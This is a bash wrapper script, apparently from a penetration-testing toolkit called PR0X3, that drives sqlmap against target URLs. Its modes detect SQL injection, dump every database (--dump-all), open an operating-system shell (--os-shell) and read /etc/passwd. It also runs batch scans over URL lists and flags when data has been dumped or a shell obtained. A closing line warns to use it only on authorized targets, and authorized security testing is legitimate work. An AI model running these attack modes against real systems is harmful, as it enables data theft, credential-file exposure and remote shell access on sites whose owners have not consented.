#!/bin/bash
# PR0X3 SQLMap Tool Wrapper
# Provides standardized SQL injection testing with PR0X3 integration

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_ROOT="$(dirname "$SCRIPT_DIR")"

# Source configuration
source "$PROJECT_ROOT/config.env" 2>/dev/null || true

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
NC='\033[0m'

# Function to run SQLMap injection test
run_sqlmap_scan() {
    local url="$1"
    local scan_type="${2:-basic}"
    local custom_options="${3:-}"

    if [[ -z "$url" ]]; then
        echo -e "${RED}❌ Error: No URL specified for SQLMap scan${NC}"
        return 1
    fi

    echo -e "${BLUE}💉 Starting SQLMap scan on $url${NC}"

    # Create output directory
    local timestamp=$(date +%Y%m%d_%H%M%S)
    local url_clean=$(echo "$url" | sed 's|https\?://||' | tr '/' '_' | tr '.' '_' | tr '?' '_')
    local output_dir="$PROJECT_ROOT/logs/${url_clean}"
    mkdir -p "$output_dir"

    # Build SQLMap command based on type
    local sqlmap_cmd="sqlmap"
    local output_dir_sqlmap="$output_dir/sqlmap_output_$timestamp"

    case "$scan_type" in
        "basic")
            sqlmap_cmd="$sqlmap_cmd -u '$url' --batch --banner --dbs"
            ;;
        "comprehensive")
            sqlmap_cmd="$sqlmap_cmd -u '$url' ${SQLMAP_DEFAULT_OPTIONS:---batch --level=3 --risk=3 --dbs --tables --columns --dump}"
            ;;
        "dump")
            sqlmap_cmd="$sqlmap_cmd -u '$url' --batch --dump-all"
            ;;
        "shell")
            sqlmap_cmd="$sqlmap_cmd -u '$url' --batch --os-shell"
            ;;
        "readfile")
            sqlmap_cmd="$sqlmap_cmd -u '$url' --batch --file-read=/etc/passwd"
            ;;
        "custom")
            sqlmap_cmd="$sqlmap_cmd -u '$url' $custom_options"
            ;;
        *)
            echo -e "${RED}❌ Unsupported scan type: $scan_type${NC}"
            return 1
            ;;
    esac

    echo -e "${YELLOW}📊 Scan Type: $scan_type${NC}"
    echo -e "${YELLOW}🎯 Target: $url${NC}"
    echo -e "${YELLOW}💾 Output: $output_dir_sqlmap${NC}"

    # Execute SQLMap scan
    echo -e "${GREEN}🚀 Executing SQLMap scan...${NC}"
    echo -e "${PURPLE}⚠️ This may take several minutes depending on the target${NC}"

    # Run SQLMap with output directory
    if eval "$sqlmap_cmd --output-dir='$output_dir_sqlmap'"; then
        echo -e "${GREEN}✅ SQLMap scan completed${NC}"

        # Parse results
        parse_sqlmap_results "$output_dir_sqlmap" "$url"

        return 0
    else
        local exit_code=$?
        echo -e "${RED}❌ SQLMap scan failed (exit code: $exit_code)${NC}"

        # Check for common errors
        if [[ $exit_code -eq 3 ]]; then
            echo -e "${YELLOW}💡 No injection vulnerability found${NC}"
        elif [[ $exit_code -eq 1 ]]; then
            echo -e "${RED}❌ Critical error - check target URL and connectivity${NC}"
        fi

        return 1
    fi
}

# Function to parse SQLMap results
parse_sqlmap_results() {
    local output_dir="$1"
    local target_url="$2"

    if [[ ! -d "$output_dir" ]]; then
        echo -e "${RED}❌ SQLMap output directory not found: $output_dir${NC}"
        return 1
    fi

    echo -e "${BLUE}📊 SQL Injection Test Results:${NC}"

    # Check for log file
    local log_file="$output_dir/log"
    if [[ -f "$log_file" ]]; then
        echo -e "${GREEN}📋 SQLMap Log Summary:${NC}"

        # Extract key findings from log
        if grep -q "Parameter.*is vulnerable" "$log_file"; then
            echo -e "${RED}🚨 VULNERABILITY FOUND: SQL Injection detected!${NC}"
            grep "Parameter.*is vulnerable" "$log_file"
        else
            echo -e "${GREEN}✅ No SQL injection vulnerabilities detected${NC}"
        fi

        # Check for database information
        if grep -q "\[.*\] \[INFO\] fetched data logged to text files" "$log_file"; then
            echo -e "${YELLOW}📊 Database information extracted${NC}"
        fi

        # Check for banner information
        if grep -q "banner:" "$log_file"; then
            echo -e "${BLUE}🖥️ Database Banner:${NC}"
            grep "banner:" "$log_file" | head -1
        fi

        # Check for database names
        if grep -q "available databases" "$log_file"; then
            echo -e "${BLUE}🗄️ Available Databases:${NC}"
            grep -A 10 "available databases" "$log_file" | grep "\[.\]" | head -5
        fi

    else
        echo -e "${YELLOW}⚠️ No SQLMap log file found${NC}"
    fi

    # Check for dumped data
    local dump_files=$(find "$output_dir" -name "*dump*" -type f 2>/dev/null)
    if [[ -n "$dump_files" ]]; then
        echo -e "${RED}💾 Data Dumped:${NC}"
        echo "$dump_files"
        echo -e "${YELLOW}⚠️ Sensitive data may have been extracted${NC}"
    fi

    # Check for shell access
    if find "$output_dir" -name "*shell*" -type f 2>/dev/null | grep -q .; then
        echo -e "${RED}🐚 SHELL ACCESS ACHIEVED${NC}"
        echo -e "${YELLOW}⚠️ SQLMap successfully obtained shell access${NC}"
    fi

    # List all output files
    echo -e "${BLUE}📁 All SQLMap output files:${NC}"
    find "$output_dir" -type f | while read -r file; do
        echo -e "  $(basename "$file") ($(stat -c%s "$file" 2>/dev/null || echo "size unknown") bytes)"
    done
}

# Function for comprehensive SQL injection testing
comprehensive_sqli_test() {
    local url="$1"
    local aggressive="${2:-false}"

    if [[ -z "$url" ]]; then
        echo -e "${RED}❌ Error: No URL specified for comprehensive SQLi testing${NC}"
        return 1
    fi

    echo -e "${BLUE}💉 Starting comprehensive SQL injection testing on $url${NC}"

    # Phase 1: Basic vulnerability detection
    echo -e "${YELLOW}🔍 Phase 1: Vulnerability detection${NC}"
    run_sqlmap_scan "$url" "basic"

    # Phase 2: Database enumeration (if vulnerable)
    echo -e "${YELLOW}🗄️ Phase 2: Database enumeration${NC}"
    run_sqlmap_scan "$url" "comprehensive"

    if [[ "$aggressive" == "true" ]]; then
        # Phase 3: Data extraction (aggressive)
        echo -e "${YELLOW}💾 Phase 3: Data extraction (aggressive)${NC}"
        run_sqlmap_scan "$url" "dump"

        # Phase 4: Attempt shell access
        echo -e "${YELLOW}🐚 Phase 4: Attempting shell access${NC}"
        run_sqlmap_scan "$url" "shell"
    fi

    echo -e "${GREEN}✅ Comprehensive SQL injection testing completed${NC}"
}

# Function to test multiple URLs from a file
batch_sqli_test() {
    local url_file="$1"

    if [[ ! -f "$url_file" ]]; then
        echo -e "${RED}❌ URL file not found: $url_file${NC}"
        return 1
    fi

    echo -e "${BLUE}📋 Starting batch SQL injection testing${NC}"

    local total_urls=$(wc -l < "$url_file")
    local vulnerable_count=0

    echo -e "${YELLOW}🎯 Testing $total_urls URLs...${NC}"

    while IFS= read -r url; do
        [[ -z "$url" ]] && continue

        echo -e "${BLUE}🔍 Testing: $url${NC}"

        if run_sqlmap_scan "$url" "basic" >/dev/null 2>&1; then
            # Check if vulnerability was found
            if [[ -f "$PROJECT_ROOT/logs/$(echo $url | sed 's|https\?://||' | tr '/' '_' | tr '.' '_')/sqlmap_output_$(date +%Y%m%d)*/*/log" ]] 2>/dev/null; then
                if grep -q "Parameter.*is vulnerable" "$PROJECT_ROOT/logs/$(echo $url | sed 's|https\?://||' | tr '/' '_' | tr '.' '_')/sqlmap_output_$(date +%Y%m%d)*/*/log" 2>/dev/null; then
                    ((vulnerable_count++))
                    echo -e "${RED}🚨 VULNERABLE: $url${NC}"
                fi
            fi
        fi
    done < "$url_file"

    echo -e "${GREEN}✅ Batch testing completed${NC}"
    echo -e "${RED}🚨 Vulnerable URLs found: $vulnerable_count/$total_urls${NC}"
}

# Main execution logic
case "$1" in
    "scan")
        shift
        run_sqlmap_scan "$1" "${2:-basic}" "$3"
        ;;
    "basic")
        shift
        run_sqlmap_scan "$1" "basic"
        ;;
    "comprehensive")
        shift
        run_sqlmap_scan "$1" "comprehensive"
        ;;
    "dump")
        shift
        run_sqlmap_scan "$1" "dump"
        ;;
    "shell")
        shift
        run_sqlmap_scan "$1" "shell"
        ;;
    "readfile")
        shift
        run_sqlmap_scan "$1" "readfile"
        ;;
    "test")
        shift
        comprehensive_sqli_test "$@"
        ;;
    "batch")
        shift
        batch_sqli_test "$1"
        ;;
    *)
        echo -e "${YELLOW}Usage: $0 <command> [options]${NC}"
        echo -e "${BLUE}Commands:${NC}"
        echo -e "  scan <url> [type] [options]     - Run SQLMap scan (basic/comprehensive/dump/shell/readfile)"
        echo -e "  test <url> [aggressive]         - Comprehensive SQLi testing"
        echo -e "  batch <file>                    - Test multiple URLs from file"
        echo ""
        echo -e "${BLUE}Examples:${NC}"
        echo -e "  $0 scan 'http://example.com/page.php?id=1'"
        echo -e "  $0 test 'http://example.com/vuln.php?id=1' true"
        echo -e "  $0 batch urls.txt"
        echo ""
        echo -e "${PURPLE}⚠️ Warning: SQLMap can be destructive. Use responsibly and only on authorized targets.${NC}"
        ;;
esac
